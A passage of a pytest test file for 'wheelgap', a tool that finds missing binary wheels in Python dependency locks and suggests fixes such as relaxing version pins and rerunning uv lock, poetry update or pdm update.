    assert step["expect"] == [{"package": "asyncpg", "at_least": "0.30.0", "targets": ["linux-aarch64"]}]


def test_structured_fix_commands_unknown_edit(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    args = asyncpg_project(tmp_path, monkeypatch, requirement="asyncpg")
    _, data, _ = gap_wheels_json(capsys, *args)
    (step,) = data["fix_commands"]
    assert "command" not in step and "cwd" not in step
    assert step["reason"] and "Relax asyncpg==0.29.0" in step["advice"]
    assert step["expect"] == [{"package": "asyncpg", "at_least": "0.30.0", "targets": ["linux-aarch64"]}]


@pytest.mark.parametrize(
    ("requirement", "specifier", "edit"),
    [
        # An upper bound or ~= gives way to at least the release; an exclusion below it is moot.
        ("asyncpg>=0.28,<0.30", ">=0.28, <0.30", "change asyncpg>=0.28,<0.30 to asyncpg>=0.30.0"),
        (
            "asyncpg~=0.29.0,!=0.29.1",
            "~=0.29.0, !=0.29.1",
            "change asyncpg~=0.29.0,!=0.29.1 to asyncpg>=0.30.0",
        ),
    ],
)
def test_fix_says_how_to_relax_an_upper_bound_that_holds_a_uv_lock_back(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, requirement, specifier, edit
):
    args = asyncpg_project(tmp_path, monkeypatch, requirement, specifier)
    _, out, _ = run(capsys, *args)
    assert f"In {tmp_path / 'pyproject.toml'}, {edit}; then, in {tmp_path}, run uv lock, then uv sync: " in out


@pytest.mark.parametrize(
    ("written", "shown"),
    [
        ("asyncpg==0.29.0", "asyncpg>=0.30.0"),
        # Only the specifier changes: the name's spelling, extras, spacing before the marker and the marker stay.
        ("asyncpg == 0.29.0", "asyncpg>=0.30.0"),
        ("AsyncPG[sa]==0.29.0", "AsyncPG[sa]>=0.30.0"),
        ("asyncpg[sa] == 0.29.0 ; python_version >= '3.10'", "asyncpg[sa]>=0.30.0 ; python_version >= '3.10'"),
        ("asyncpg (==0.29.0)", "asyncpg>=0.30.0"),
        ("asyncpg<0.30,!=0.29.1", "asyncpg>=0.30.0"),  # <0.30 leaves 0.30.0 out; !=0.29.1 is moot
        ("asyncpg<1,!=0.30.1", "asyncpg>=0.30.0,<1,!=0.30.1"),
        ("not a requirement", None),
        ("asyncpg @ https://example.com/asyncpg.tar.gz", None),
    ],
)
def test_fix_relaxed_changes_only_the_specifier(written, shown):
    assert fix.relaxed(written, "0.30.0") == shown


def test_fix_quotes_the_requirement_as_the_file_writes_it(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #862 review: asyncpg[sa]==0.29.0 was quoted as asyncpg==0.29.0, which isn't in the file, and replaced by
    # asyncpg>=0.30.0, which drops the extra (lxml[html_clean] lost lxml-html-clean); spaces broke a find-and-replace.
    written = "AsyncPG[sa] == 0.29.0 ; python_version >= '3.10'"
    metadata = (
        '{ name = "asyncpg", extras = ["sa"], specifier = "==0.29.0", marker = "python_full_version >= \'3.10\'" }'
    )
    args = asyncpg_project(tmp_path, monkeypatch, written, metadata=metadata)
    _, out, _ = run(capsys, *args)
    new = "AsyncPG[sa]>=0.30.0 ; python_version >= '3.10'"
    assert (
        f"In {tmp_path / 'pyproject.toml'}, change {written} to {new}; then, in {tmp_path}, run uv lock, then " in out
    )
    cell = gap_wheels_json(capsys, *args)[1]["packages"][0]["fix"]["linux-aarch64"]
    assert cell["edits"] == [{"file": str(tmp_path / "pyproject.toml"), "from": written, "to": new}]


@pytest.mark.parametrize("both", [False, True])
def test_fix_names_the_workspace_member_whose_pin_holds_a_uv_lock_back(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch, both
):
    # #862 review: the pin was only in packages/svc/pyproject.toml, and the advice named the root's pyproject.toml,
    # where editing changes nothing. Each member that pins it is named, by its path.
    members = [("packages/svc", "asyncpg==0.29.0")] + ([("packages/web", "asyncpg<0.30")] if both else [])
    args = asyncpg_project(tmp_path, monkeypatch, members=members, metadata=None)
    if both:  # the lock records each member's own specifier
        lock = (tmp_path / "uv.lock").read_text(encoding="utf-8")
        at = lock.rindex('specifier = "==0.29.0"')
        (tmp_path / "uv.lock").write_text(lock[:at] + 'specifier = "<0.30"' + lock[at + 22 :], encoding="utf-8")
    _, out, _ = run(capsys, *args)
    svc, web = (str(tmp_path / "packages" / m / "pyproject.toml") for m in ("svc", "web"))
    edit = f"In {svc}, change asyncpg==0.29.0 to asyncpg>=0.30.0"
    if both:
        edit += f"; in {web}, change asyncpg<0.30 to asyncpg>=0.30.0"
    assert f"{edit}; then, in {tmp_path}, run uv lock, then uv sync: " in out
    assert f"In {tmp_path / 'pyproject.toml'}" not in out and "--upgrade-package" not in out
    if not both:
        assert f"(needs {svc}'s asyncpg==0.29.0 relaxed)" in out


def test_fix_says_what_to_relax_when_it_cant_tell_where(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # The lock records asyncpg==0.29.0, but no pyproject.toml writes it (dependencies read from a requirements file,
    # a stale lock): no edit is named. uv lock gets --upgrade-package, which moves it once the requirement is
    # relaxed, and --refresh-package for the project, whose built metadata uv would otherwise reuse.
    args = asyncpg_project(tmp_path, monkeypatch, requirement="asyncpg")
    _, out, _ = run(capsys, *args)
    assert (
        "Relax asyncpg==0.29.0 where the project requires it, so it allows asyncpg==0.30.0; then, in "
        f"{tmp_path}, run uv lock --upgrade-package asyncpg --refresh-package app, then uv sync: "
    ) in out
    assert "change asyncpg" not in out
    assert gap_wheels_json(capsys, *args)[1]["packages"][0]["fix"]["linux-aarch64"]["edits"] is None


def test_fix_counts_a_pin_whose_marker_it_cant_decide_as_holding_it_back(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    # #862 re-review: asyncpg==0.29.0; platform_release >= '0' got uv lock --upgrade-package asyncpg, which can't move
    # past the pin, and the pin wasn't named. A marker wheelgap can't decide may hold: the edit comes first.
    written = "asyncpg==0.29.0; platform_release >= '0'"
    metadata = '{ name = "asyncpg", specifier = "==0.29.0", marker = "platform_release >= \'0\'" }'
    args = asyncpg_project(tmp_path, monkeypatch, written, metadata=metadata)
    _, out, _ = run(capsys, *args)
    new = "asyncpg>=0.30.0; platform_release >= '0'"
    assert (
        f"In {tmp_path / 'pyproject.toml'}, change {written} to {new}; then, in {tmp_path}, run uv lock, then " in out
    )
    assert "--upgrade-package" not in out


def test_fix_says_to_edit_a_scripts_pin_before_locking_it(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #862 review: a script lock got uv lock --script ... --upgrade-package, which can't move past the script's pin.
    args = asyncpg_project(tmp_path, monkeypatch)
    script = tmp_path / "tool.py"
    script.write_text('# /// script\n# dependencies = ["asyncpg == 0.29.0"]\n# ///\nprint()\n', encoding="utf-8")
    lock = (tmp_path / "uv.lock").read_text(encoding="utf-8")
    lock = (
        lock[: lock.index("[[package]]")]
        + '[manifest]\nrequirements = [{ name = "asyncpg", specifier = "==0.29.0" }]\n\n'
    )
    lock += (
        (tmp_path / "uv.lock")
        .read_text(encoding="utf-8")
        .split('[[package]]\nname = "asyncpg"', 1)[1]
        .join(['[[package]]\nname = "asyncpg"', ""])
    )
    (tmp_path / "tool.py.lock").write_text(lock, encoding="utf-8")
    args[0] = str(tmp_path / "tool.py.lock")
    _, out, _ = run(capsys, *args)
    assert (
        f"In the # /// script block of {script}, change asyncpg == 0.29.0 to asyncpg>=0.30.0; then run "
        f"uv lock --script {script}: "
    ) in out
    assert "--upgrade-package" not in out


def test_fix_says_nothing_about_a_constraint_it_doesnt_read():
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    row = Row(Package("x", "1"), {target: Status.SOURCE})  # a transitive dependency: no requirement of the project
    cell = fix.Cell(row, target, Source("uv.lock", kind="uv", uv_packages=[]), fix.UPGRADE, version="2")
    assert fix.constraint(cell) is None
    lock = Source("poetry.lock", kind="poetry")
    assert fix.constraint(fix.Cell(Row(Package("x", "1", spec=">=1"), {}), target, lock, fix.UPGRADE, "2")) is None


@pytest.mark.parametrize(
    "kind,label,expected",
    [
        (
            "poetry",
            "poetry.lock",
            "Run poetry update x for poetry.lock: it stays within pyproject.toml's constraints and picks the newest "
            "release they allow, so check that it's at least x==2 (widen the constraint if not), then run wheelgap "
            "again.",
        ),
        ("pdm", "pdm.lock", "Run pdm update x for pdm.lock: it stays within pyproject.toml's constraints"),
        ("pylock", "pylock.toml", "Upgrade to x==2 with the tool that made pylock.toml, then lock again."),
        ("pipfile", "Pipfile.lock", "Upgrade to x==2 with the tool that made Pipfile.lock, then lock again."),
        ("conda-env", "environment.yml", "In environment.yml's pip: list, change the pins to x==2."),
        (
            "script",
            "example.py",
            "In example.py's # /// script block, change the requirements to x==2; with no lock beside it, "
            "uv run example.py resolves the block again when it changes.",
        ),
        ("pyproject", "pyproject.toml", "In pyproject.toml, change the requirements so they allow x==2."),
        (None, "x==1", "Use x==2 instead."),
    ],
)
def test_fix_upgrade_how_per_input(kind, label, expected):
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, Source(label, kind=kind), fix.UPGRADE, "2")
    assert fix.how(cell.source, [cell])[0].startswith(expected)


def test_fix_lockless_script_advice_gives_each_command_its_own_code_span(capsys, fake_pypi, gap_wheels, tmp_path):
    # #862 review: the Markdown nested the file's code span in the command's (`uv run `tool.py``).
    script = tmp_path / "tool.py"
    script.write_text('# /// script\n# dependencies = ["fixme==1.0"]\n# ///\nprint()\n', encoding="utf-8")
    args = [str(script), "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, md, _ = run(capsys, *args, "--markdown")
    assert (
        "In `tool.py`'s `# /// script` block, change the requirements to `fixme==1.3`; with no lock beside it, "
        "`uv run tool.py` resolves the block again when it changes."
    ) in md
    cell = gap_wheels_json(capsys, *args)[1]["packages"][0]["fix"]["win-arm64"]
    assert [p["text"] for p in cell["how_parts"] if p["code"]] == [
        "tool.py",
        "# /// script",
        "fixme==1.3",
        "uv run tool.py",
    ]


def test_fix_uv_script_lock_upgrade_command():
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source("example.py.lock", kind="uv", uv_script="tools/example.py")
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2")
    assert fix.how(source, [cell]) == [
        "For example.py's lock, run uv lock --script tools/example.py --upgrade-package x: uv moves each to the "
        "newest release your constraints allow, so check that it's at least x==2, then run wheelgap again."
    ]


def test_fix_private_package_gets_no_upgrade_lookup(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path, "--extra-index-url https://pkgs.example.com/simple\nfixme==1.0\n")
    code, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert code == 1 and not [url for url in fake_pypi if url.endswith("/fixme/json")]
    assert "->" not in out and f"\n{summary(1, 0, 0, 0, unchecked=1)}\n" in out
    assert "No fix yet" not in out  # not known to have no fix: it wasn't checked
    assert (
        "Newer releases of fixme weren't looked up: wheelgap can't tell they come from PyPI, so their names stay "
        "private (see how-it-works.md#pypi-origin).\n"
    ) in out


def test_fix_with_another_index_makes_no_upgrade_lookup(capsys, fake_pypi, fake_simple, gap_wheels):
    code, out, _ = run(capsys, "fixme==1.0", *BOTH_WINDOWS, "--fix", "--index-url", "https://pkgs.example.com/simple")
    assert code == 1 and not fake_pypi and "->" not in out
    assert f"\n{summary(2, 0, 0, 0, unchecked=2)}\n" in out
    assert (
        "Newer releases of fixme weren't looked up: packages may come from another index (--index-url), so no names "
        "went to pypi.org.\n"
    ) in out


def test_fix_no_binary_has_no_fix_and_no_lookup(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path, "--no-binary fixme\nfixme==1.0\n")
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.0: --no-binary, so pip uses no wheel for it for win-arm64\n" in out
    assert not [url for url in fake_pypi if url.endswith("/fixme/json")]


def test_fix_names_each_release_when_no_one_release_covers_every_target(capsys, fake_pypi, gap_wheels):
    # laggard (tests/conftest.py): 1.1 has the Windows wheel, only 1.3 the macOS one, and 1.3 has no Windows wheel.
    _, out, _ = run(capsys, "laggard==1.0", "-p", "3.13", "-t", "win-amd64,macos-arm64", "--fix")
    assert "  laggard 1.0 -> 1.1: win-amd64\n  laggard 1.0 -> 1.3: macos-arm64\n" in out
    assert (
        "No one release of laggard has wheels for all of these targets (laggard==1.1 for win-amd64; laggard==1.3 for "
        "macos-arm64): pick the one for the targets you need.\n" in out
    )
    assert "Use laggard==" not in out  # one input can't pin both


def test_fix_never_offers_an_upgrade_that_drops_a_wheel(capsys, fake_pypi, gap_wheels):
    # wheellost 1.1 has the Windows wheel but drops 1.0's Linux one.
    _, out, _ = run(capsys, "wheellost==1.0", "-p", "3.13", "-t", "linux-x86_64,win-amd64", "--fix")
    assert "->" not in out
    assert (
        "  wheellost 1.0: every newer release with a wheel drops one it has elsewhere for win-amd64 (1.1 has none for "
        "linux-x86_64)\n"
    ) in out
    assert "ask for a wheel" not in out  # upstream has one: asking doesn't help


def test_fix_says_when_only_abi3_wheels_block_free_threaded_python(capsys, fake_pypi, gap_wheels):
    code, out, _ = run(capsys, "abi3only==1.0", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert code == 1
    assert (
        "  abi3only 1.0: no newer release has a wheel for win-arm64; only abi3 wheels for win-arm64, which "
        "free-threaded Python can't use: ask abi3only for a cp314t wheel at https://github.com/example/abi3only/issues\n"
    ) in out
    _, data, _ = gap_wheels_json(capsys, "abi3only==1.0", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["packages"][0]["fix"]["win-arm64"] == {
        "kind": "none",
        "reason": "no_newer_release",
        "abi3_only": True,
        "build_packages": None,
    }
    _, out, _ = run(capsys, "nowheels==0.9", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "abi3" not in out  # only when that's the reason


def test_fix_annotation_leads_with_the_upgrade(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    monkeypatch.setenv("GITHUB_WORKSPACE", str(tmp_path))
    _fixme_gap_wheels(gap_wheels)
    reqs = _fixme_requirements(tmp_path)
    _, out, _ = run(capsys, reqs, *BOTH_WINDOWS, "--fix", "--github-annotations")
    (line,) = [ln for ln in _annotations(out) if "fixme 1.0" in ln and ln.startswith("::error")]
    assert (
        "Upgrade: fixme 1.4 has the wheel for win-arm64, win-amd64 (an official release); the --fix section of the log "
        "says how. If you can't upgrade: a gap wheel on wheelgap's gap wheel index fills win-arm64"
    ) in line
    (other,) = [ln for ln in _annotations(out) if "nowheels 0.9" in ln]
    assert "Upgrade" not in other and " A gap wheel on wheelgap's gap wheel index fills win-arm64" in other


def test_fix_names_the_file_that_pins_the_package(capsys, fake_pypi, gap_wheels, tmp_path):
    (tmp_path / "base.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "top.txt").write_text("-r base.txt\n", encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "top.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "In base.txt, change the pins to fixme==1.3.\n" in out


def test_fix_says_a_constraints_file_pin_holds_the_upgrade_back(capsys, fake_pypi, gap_wheels, tmp_path):
    (tmp_path / "c.txt").write_text("fixme==1.0\n", encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("-c c.txt\nfixme\n", encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.0 -> 1.3: win-arm64 (needs fixme==1.0 in the -c constraints of requirements.txt relaxed)\n" in out
    # The -c pin holds it back whatever the line says: relaxing it comes first, then the line.
    assert (
        "Relax fixme==1.0 in the -c constraints of requirements.txt so it allows fixme==1.3.\n"
        "In requirements.txt, change the requirements to fixme==1.3.\n"  # its line is a bare name
    ) in out


def test_fix_counts_packages_not_looked_up_apart_in_json(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path, "--extra-index-url https://pkgs.example.com/simple\nfixme==1.0\n")
    _, data, _ = gap_wheels_json(capsys, reqs, *BOTH_WINDOWS, "--fix")
    assert data["fix_summary"] == {
        "gaps": 2,
        "upgrade": 0,
        "gap_wheel": 0,
        "none": 0,
        "not_looked_up": 2,
        "uv_may_fork": 0,
    }
    assert data["packages"][0]["fix"]["win-arm64"] == {
        "kind": "none",
        "reason": "not_looked_up",
        "abi3_only": False,
        "build_packages": None,
    }


def pyfork_uv_lock():
    return (
        'version = 1\nrequires-python = ">=3.13"\n\n'
        '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
        'dependencies = [{ name = "pyfork" }]\n\n'
        '[[package]]\nname = "pyfork"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'sdist = { url = "https://files.example/pyfork-1.0.tar.gz" }\n'
        'wheels = [{ url = "https://files.example/pyfork-1.0-cp313-cp313-manylinux_2_17_x86_64.whl" }]\n'
    )


def test_fix_says_uv_may_fork_where_only_another_pythons_wheel_is_lost(capsys, fake_pypi, gap_wheels, tmp_path):
    # pyfork 2.0 has the 3.14 wheel but none for 3.13, which 1.0 has: pip would lose it, uv may fork per Python.
    (tmp_path / "uv.lock").write_text(pyfork_uv_lock(), encoding="utf-8")
    args = ["-p", "3.13,3.14", "-t", "linux-x86_64", "--fix"]
    code, out, _ = run(capsys, str(tmp_path / "uv.lock"), *args)
    assert code == 1
    assert (
        "Maybe, with uv:\n"
        "  pyfork 1.0: every newer release with a wheel drops one it has on another Python for 3.14 linux-x86_64 (2.0 "
        "has none for 3.13 linux-x86_64); uv may fork pyfork per Python: try uv lock --upgrade-package pyfork in "
        f"{tmp_path} and run wheelgap again\n"
    ) in out
    assert "No fix yet" not in out and "; 1 may be fixed by an upgrade uv locks per Python." in out
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), *args)
    assert data["fix_summary"]["uv_may_fork"] == 1 and data["fix_summary"]["none"] == 0
    # pip has no forks: a requirements file pins one release for every Python.
    _, out, _ = run(capsys, "pyfork==1.0", *args)
    assert "No fix yet:\n  pyfork 1.0: every newer release with a wheel drops one it has elsewhere for 3.14" in out
    assert "uv may fork" not in out
    # #827: --json says what the line says, the nearest release and what it drops, and no command to try.
    _, data, _ = gap_wheels_json(capsys, "pyfork==1.0", *args)
    assert data["packages"][0]["fix"]["3.14 linux-x86_64"] == {
        "kind": "none",
        "reason": "loses_wheel",
        "abi3_only": False,
        "build_packages": None,
        "drops": {"version": "2.0", "targets": ["3.13 linux-x86_64"]},
        "blocked": None,
    }


# #827's repros, with the releases PyPI had then: pyyaml 6.0.4 has the Python 3.15 wheels 6.0.3 lacks, and lz4 4.4.5
# and orjson 3.13.0 have no newer release; the gap wheel index has 3.15 wheels of all three.
REPRO_827 = {
    "lz4": {"4.4.5": ["lz4-4.4.5-cp314-cp314-manylinux_2_17_x86_64.whl", "lz4-4.4.5.tar.gz"]},
    "orjson": {"3.13.0": ["orjson-3.13.0-cp315-cp315-win_amd64.whl", "orjson-3.13.0.tar.gz"]},
    "pyyaml": {
        "6.0.3": ["pyyaml-6.0.3-cp314-cp314-manylinux_2_17_x86_64.whl", "pyyaml-6.0.3.tar.gz"],
        "6.0.4": [
            "pyyaml-6.0.4-cp315-cp315-manylinux_2_17_x86_64.whl",
            "pyyaml-6.0.4-cp315-cp315-win_amd64.whl",
            "pyyaml-6.0.4.tar.gz",
        ],
    },
}
REPRO_827_ARGS = [
    "lz4==4.4.5",
    "pyyaml==6.0.3",
    "orjson==3.13.0",
    "-p",
    "3.15",
    "-t",
    "linux-x86_64",
    "-t",
    "win-amd64",
]


def test_fix_json_marks_a_gap_wheel_an_upgrade_also_fixes_as_the_fallback(capsys, fake_pypi, gap_wheels, monkeypatch):
    # #827: the pyyaml 6.0.3 gap wheel was listed in gap_wheels with nothing saying 6.0.4 fixes the same gap.
    for name, releases in REPRO_827.items():
        monkeypatch.setitem(FAKE_INDEX, name, releases)
    for name, version, tags in [
        ("lz4", "4.4.5", "cp315-cp315-manylinux_2_17_x86_64"),
        ("lz4", "4.4.5", "cp315-cp315-win_amd64"),
        ("orjson", "3.13.0", "cp315-cp315-manylinux_2_17_x86_64"),
        ("pyyaml", "6.0.3", "cp315-cp315-manylinux_2_17_x86_64"),
    ]:
        gap_wheels.add(name, version, f"{name}-{version}-{tags}.whl")
    _, out, _ = run(capsys, *REPRO_827_ARGS, "--fix")
    assert "  pyyaml 6.0.3 -> 6.0.4: linux-x86_64, win-amd64\n" in out
    assert "  pyyaml 6.0.3: linux-x86_64 (if you can't upgrade pyyaml)\n" in out
    _, data, _ = gap_wheels_json(capsys, *REPRO_827_ARGS, "--fix")
    assert [(w["name"], w["target"], w["unofficial"], w["fallback"]) for w in data["gap_wheels"]] == [
        ("lz4", "linux-x86_64", True, False),
        ("lz4", "win-amd64", True, False),
        ("orjson", "linux-x86_64", True, False),
        ("pyyaml", "linux-x86_64", True, True),
    ]


def test_fix_json_gives_a_uv_may_fork_cell_what_the_text_says(capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch):
    # #827: numpy 1.26.4 has no 3.13 wheel; 2.1.0 has one, but its Requires-Python leaves out 3.9, which 1.26.4 has a
    # wheel for. The JSON cell said only {"kind": "none", "reason": "uv_may_fork"}.
    cp = "manylinux_2_17_x86_64"
    monkeypatch.setitem(
        FAKE_INDEX,
        "numpy",
        {
            "1.26.4": [f"numpy-1.26.4-cp39-cp39-{cp}.whl", f"numpy-1.26.4-cp312-cp312-{cp}.whl", "numpy-1.26.4.tar.gz"],
            "2.0.2": [f"numpy-2.0.2-cp39-cp39-{cp}.whl", f"numpy-2.0.2-cp312-cp312-{cp}.whl", "numpy-2.0.2.tar.gz"],
            "2.1.0": [
                {"filename": f"numpy-2.1.0-cp313-cp313-{cp}.whl", "requires_python": ">=3.10"},
                {"filename": "numpy-2.1.0.tar.gz", "requires_python": ">=3.10"},
            ],
        },
    )
    (tmp_path / "uv.lock").write_text(
        'version = 1\nrequires-python = ">=3.9"\n\n'
        '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
        'dependencies = [{ name = "numpy" }]\n\n'
        '[[package]]\nname = "numpy"\nversion = "1.26.4"\nsource = { registry = "https://pypi.org/simple" }\n'
        'sdist = { url = "https://files.example/numpy-1.26.4.tar.gz" }\n'
        f'wheels = [{{ url = "https://files.example/numpy-1.26.4-cp39-cp39-{cp}.whl" }}, '
        f'{{ url = "https://files.example/numpy-1.26.4-cp312-cp312-{cp}.whl" }}]\n',
        encoding="utf-8",
    )
    args = [str(tmp_path / "uv.lock"), "-p", "3.9", "-p", "3.13", "-t", "linux-x86_64", "--fix"]
    _, out, _ = run(capsys, *args)
    assert (
        "  numpy 1.26.4: every newer release with a wheel drops one it has on another Python for 3.13 linux-x86_64 "
        "(2.1.0 has none for 3.9 linux-x86_64); uv may fork numpy per Python: try uv lock --upgrade-package numpy in "
        f"{tmp_path} and run wheelgap again\n"
    ) in out
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["packages"][0]["fix"] == {
        "3.13 linux-x86_64": {
            "kind": "none",
            "reason": "uv_may_fork",
            "abi3_only": False,
            "build_packages": None,
            "drops": {"version": "2.1.0", "targets": ["3.9 linux-x86_64"]},
            "blocked": None,
            "try": "uv lock --upgrade-package numpy",
            "try_in": str(tmp_path),
        }
    }


def test_fix_shows_a_ranged_requirement_as_written(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path, "fixme>=1.0,<1.3\n")  # packaging's own order would be <1.3,>=1.0
    _, out, _ = run(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  fixme 1.2 -> 1.3: win-arm64 (needs requirements.txt's fixme>=1.0,<1.3 relaxed)\n" in out
    assert "In requirements.txt, change the requirements to fixme==1.3.\n" in out  # a range, not a pin


def test_fix_gap_wheels_are_a_fallback_only_after_an_upgrade(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    _, out, _ = run(capsys, *NOWHEELS, "--fix")
    assert f"\n{gapwheels.HEAD}\n" in out and "As a fallback" not in out


def test_explain_fix_leads_with_the_upgrade_under_each_target(capsys, fake_pypi, gap_wheels, tmp_path):
    _fixme_gap_wheels(gap_wheels)
    _, out, _ = run(capsys, _fixme_requirements(tmp_path), *BOTH_WINDOWS, "--fix", "--explain")
    assert (
        "  upgrade: fixme 1.4 has the wheel (an official release; see the --fix section)\n"
        f"  if you can't upgrade, gap wheel for win-arm64: {gapwheels.UNOFFICIAL}\n"
    ) in out
    assert f"  gap wheel for win-arm64: {gapwheels.UNOFFICIAL}\n" in out  # nowheels: no upgrade, so no "if"


def test_fix_says_no_uv_fork_when_the_newer_release_still_admits_the_older_python(
    capsys, fake_pypi, gap_wheels, tmp_path, monkeypatch
):
    # 2.0 drops the 3.13 wheel but its Requires-Python admits 3.13: uv would build it there, so no fork helps.
    monkeypatch.setitem(
        FAKE_INDEX["pyfork"],
        "2.0",
        ["pyfork-2.0-cp314-cp314-manylinux_2_17_x86_64.whl", "pyfork-2.0.tar.gz"],
    )
    (tmp_path / "uv.lock").write_text(pyfork_uv_lock(), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix")
    assert "uv may fork" not in out
    assert "No fix yet:\n  pyfork 1.0: every newer release with a wheel drops one it has elsewhere for 3.14" in out


def test_fix_uv_may_fork_only_where_the_project_allows_the_release(capsys, fake_pypi, gap_wheels, tmp_path):
    lock = pyfork_uv_lock().replace(
        'dependencies = [{ name = "pyfork" }]\n',
        'dependencies = [{ name = "pyfork" }]\n\n[package.metadata]\n'
        'requires-dist = [{ name = "pyfork", specifier = "<2" }]\n',
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix")
    assert "uv may fork" not in out
    assert (
        "No fix yet:\n  pyfork 1.0: every newer release with a wheel drops one it has elsewhere for 3.14 linux-x86_64 "
        "(2.0 has none for 3.13 linux-x86_64) (pyproject.toml's pyfork<2 leaves out 2.0)\n"
    ) in out
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix")
    cell = data["packages"][0]["fix"]["3.14 linux-x86_64"]
    assert (cell["reason"], cell["drops"]) == ("loses_wheel", {"version": "2.0", "targets": ["3.13 linux-x86_64"]})
    assert cell["blocked"] == {
        "file": "pyproject.toml",
        "requirements": ["pyfork<2"],
        "allows": False,
        "via": "requirement",
    }
    assert "try" not in cell


def test_fix_uv_may_fork_names_the_script_for_a_script_lock(capsys, fake_pypi, gap_wheels, tmp_path):
    (tmp_path / "tool.py.lock").write_text(
        pyfork_uv_lock().replace(
            '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
            'dependencies = [{ name = "pyfork" }]\n\n',
            '[manifest]\nrequirements = [{ name = "pyfork" }]\n\n',
        ),
        encoding="utf-8",
    )
    _, out, _ = run(capsys, str(tmp_path / "tool.py.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix")
    assert f"try uv lock --script {tmp_path / 'tool.py'} --upgrade-package pyfork and run wheelgap again" in out
    args = [str(tmp_path / "tool.py.lock"), "-p", "3.13,3.14", "-t", "linux-x86_64", "--fix"]
    cell = gap_wheels_json(capsys, *args)[1]["packages"][0]["fix"]["3.14 linux-x86_64"]
    assert (cell["try"], cell["try_in"]) == (f"uv lock --script {tmp_path / 'tool.py'} --upgrade-package pyfork", None)


def test_fix_moves_a_pre_release_pin_to_a_final_release(capsys, fake_pypi, gap_wheels, monkeypatch):
    # grpcio 1.58.0rc1 got 1.59.0rc1 although 1.59.0 has the wheel (#825).
    arm = "cp314-cp314t-win_arm64"
    monkeypatch.setitem(
        FAKE_INDEX,
        "prepin",
        {
            "1.0rc1": ["prepin-1.0rc1.tar.gz"],
            "1.1rc1": [f"prepin-1.1rc1-{arm}.whl"],
            "1.1": [f"prepin-1.1-{arm}.whl"],
            "1.2rc1": ["prepin-1.2rc1-cp314-cp314t-win_amd64.whl"],
        },
    )
    _, out, _ = run(capsys, "prepin==1.0rc1", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "  prepin 1.0rc1 -> 1.1: win-arm64\nUse prepin==1.1 instead.\n" in out
    _, data, _ = gap_wheels_json(capsys, "prepin==1.0rc1", "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["packages"][0]["fix"]["win-arm64"]["prerelease"] is False
    # No final release has the win-amd64 wheel: the pre-release is named, and said to be one.
    _, out, _ = run(capsys, "prepin==1.0rc1", "-p", "3.14t", "-t", "win-amd64", "--fix")
    assert "  prepin 1.0rc1 -> 1.2rc1 (a pre-release): win-amd64\n" in out
    _, out, _ = run(capsys, "prepin==1.0rc1", "-p", "3.14t", "-t", "win-amd64", "--fix", "--markdown")
    assert "- `prepin 1.0rc1 -> 1.2rc1` (a pre-release): win-amd64\n" in out
    _, data, _ = gap_wheels_json(capsys, "prepin==1.0rc1", "-p", "3.14t", "-t", "win-amd64", "--fix")
    assert data["packages"][0]["fix"]["win-amd64"] | {"how": None, "how_parts": None} == {
        "kind": "upgrade",
        "version": "1.2rc1",
        "prerelease": True,
        "exclude_newer": None,
        "how": None,
        "how_parts": None,
        "constraint": None,
        "edits": [],
        "gap_wheel": None,
    }


@pytest.mark.parametrize(
    "requires,said",
    [
        # #823: numpy<2 for Python < 3.13 and numpy>=1.26 for 3.13: only the second applies to a 3.13 target.
        (
